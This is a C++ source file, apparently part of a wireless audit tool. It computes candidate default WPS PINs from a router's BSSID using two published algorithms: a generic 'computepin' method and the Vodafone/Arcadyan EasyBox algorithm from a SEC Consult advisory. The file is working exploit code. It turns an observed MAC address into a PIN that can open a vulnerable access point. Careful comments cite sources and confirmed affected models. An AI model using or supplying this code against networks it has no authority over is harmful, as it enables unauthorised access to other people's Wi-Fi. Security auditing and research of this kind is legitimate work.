#include "cr/default_pin_candidates.h"

#include <cstdint>

namespace cr {
namespace {

// Standard WPS 8th-digit checksum. Independently re-derived three times
// while sourcing this file (this project's own audit.cpp wps_checksum,
// cr::wps_classic_pin_recovery.cpp, and the accum loop in the SEC Consult
// EasyBox proof-of-concept below) -- all three match.
unsigned wps_checksum(const char digits7[7]) {
    unsigned sum = 0;
    for (size_t i = 0; i < 7; ++i)
        sum += static_cast<unsigned>(digits7[i] - '0') * ((i % 2) ? 1u : 3u);
    return (10 - sum % 10) % 10;
}

std::string make_pin(uint32_t seven_digit_value) {
    char buf[8];
    uint32_t v = seven_digit_value % 10000000u;
    for (int i = 6; i >= 0; --i) {
        buf[i] = static_cast<char>('0' + v % 10);
        v /= 10;
    }
    char eighth = static_cast<char>('0' + wps_checksum(buf));
    return std::string(buf, 7) + eighth;
}

// "Generic/ComputePIN-style" default PIN. Source:
// github.com/bertof/WPS-pin-generator, Generator/bertofGenerator/
// Generator.cpp (fetched and read 2026-11-28), which credits the original
// discovery to "zhaochunsheng" (a forum script named "computepinC83A35")
// and describes it in its own README as "an algorithm commonly found on
// commercial routers" -- i.e. a broad claim this project could not tie to
// one confirmed vendor or OUI from any source checked. Formula: take the
// MAC's last 3 bytes as a 24-bit integer, mod 10,000,000, then the
// standard WPS checksum digit.
//
// The original source pads a short (<7-digit) result with TRAILING zeros
// via a float log10/pow shift (e.g. 123 -> 1230000), which looks like an
// artifact of how that implementation handles the common case rather than
// an intentional design; this reimplementation zero-pads on the LEFT
// instead (e.g. 123 -> 0000123), which is the padding a real 8-digit WPS
// PIN needs. The two only differ when the mod result has under 7 digits.
std::string generic_computepin(const Bssid& bssid) {
    const uint32_t n = (static_cast<uint32_t>(bssid.octets[3]) << 16) |
                       (static_cast<uint32_t>(bssid.octets[4]) << 8) |
                       static_cast<uint32_t>(bssid.octets[5]);
    return make_pin(n);
}

// Arcadyan/Astoria "EasyBox" default PIN algorithm. Source: SEC Consult
// Vulnerability Lab Security Advisory 20130805-0, "Vodafone EasyBox
// Default WPS PIN Algorithm Weakness" (Stefan Viehböck; found 2012-12-01,
// published 2013-08-05;
// https://sec-consult.com/vulnerability-lab/advisory/vodafone-easybox-default-wps-pin-algorithm-weakness/),
// fetched and its published Python proof-of-concept read 2026-11-28.
// Confirmed vulnerable per that advisory: EasyBox 802 (all versions, no
// vendor patch) and EasyBox 803 (units produced before August 2011).
// EasyBox 903 is flagged there as possibly affected but UNCONFIRMED. The
// devices are "manufactured by Arcadyan/Astoria Networks and rebranded
// for Vodafone Germany"; the advisory gives no OUI, so this applies by
// MODEL, not by BSSID prefix -- nothing here checks the model, and a
// match from cr::identify_vendor against Arcadyan's OUIs (cr/vendor_id.h)
// is a hint, not confirmation that a given device is an EasyBox 802/803.
//
// This is an independent reimplementation of the algorithm the advisory's
// PoC describes (combining nibbles of the MAC's last two bytes with a
// MAC-derived "serial" via XOR/addition), not a copy of the published
// script; cross-checked against that script's own output for its
// published example BSSID (38:22:9D:11:22:33 -> PIN 08413147) in
// tests/run-default-pin-candidates.sh.
std::string arcadyan_easybox_pin(const Bssid& bssid) {
    uint8_t mac_nibble[12];
    for (size_t i = 0; i < 6; ++i) {
        mac_nibble[i * 2] = static_cast<uint8_t>(bssid.octets[i] >> 4);
        mac_nibble[i * 2 + 1] = static_cast<uint8_t>(bssid.octets[i] & 0xf);
    }
    // Derived "serial": the MAC's last two bytes as a decimal number,
    // zero-padded to 5 digits; only digits 5-9 (indices into a notional
    // 10-char "R----DDDDD" string) are ever used below.
    unsigned serial_decimal = (static_cast<unsigned>(bssid.octets[4]) << 8) | bssid.octets[5];
    serial_decimal %= 100000u;
    uint8_t serial_digit[5];
    for (int i = 4; i >= 0; --i) {
        serial_digit[i] = static_cast<uint8_t>(serial_decimal % 10);
        serial_decimal /= 10;
    }
    // sn_digit[5..9] correspond to the PoC's sn_int[5..9].
    const uint8_t* sn = serial_digit;

    const uint8_t k1 = static_cast<uint8_t>((sn[1] + sn[2] + mac_nibble[10] + mac_nibble[11]) & 0xf);
    const uint8_t k2 = static_cast<uint8_t>((sn[3] + sn[4] + mac_nibble[8] + mac_nibble[9]) & 0xf);
    uint8_t hpin[7];
    hpin[0] = static_cast<uint8_t>(k1 ^ sn[4]);
    hpin[1] = static_cast<uint8_t>(k1 ^ sn[3]);
    hpin[2] = static_cast<uint8_t>(k2 ^ mac_nibble[9]);
    hpin[3] = static_cast<uint8_t>(k2 ^ mac_nibble[10]);
    hpin[4] = static_cast<uint8_t>(mac_nibble[10] ^ sn[4]);
    hpin[5] = static_cast<uint8_t>(mac_nibble[11] ^ sn[3]);
    hpin[6] = static_cast<uint8_t>(k1 ^ sn[2]);

    uint32_t hex_value = 0;
    for (size_t i = 0; i < 7; ++i) hex_value = (hex_value << 4) | (hpin[i] & 0xf);
    return make_pin(hex_value);
}

}  // namespace

std::vector<DefaultPinCandidate> default_pin_candidates(const Bssid& bssid) {
    std::vector<DefaultPinCandidate> out;
    out.push_back(DefaultPinCandidate{
        generic_computepin(bssid), "generic-computepin",
        "bertof/WPS-pin-generator (zhaochunsheng/computepinC83A35); broad "
        "claim, no confirmed vendor/OUI"});
    out.push_back(DefaultPinCandidate{
        arcadyan_easybox_pin(bssid), "arcadyan-easybox",
        "SEC Consult advisory 20130805-0: Vodafone EasyBox 802 (all), 803 "
        "(pre-Aug-2011); Arcadyan/Astoria; applies by model, not OUI"});
    return out;
}

}  // namespace cr
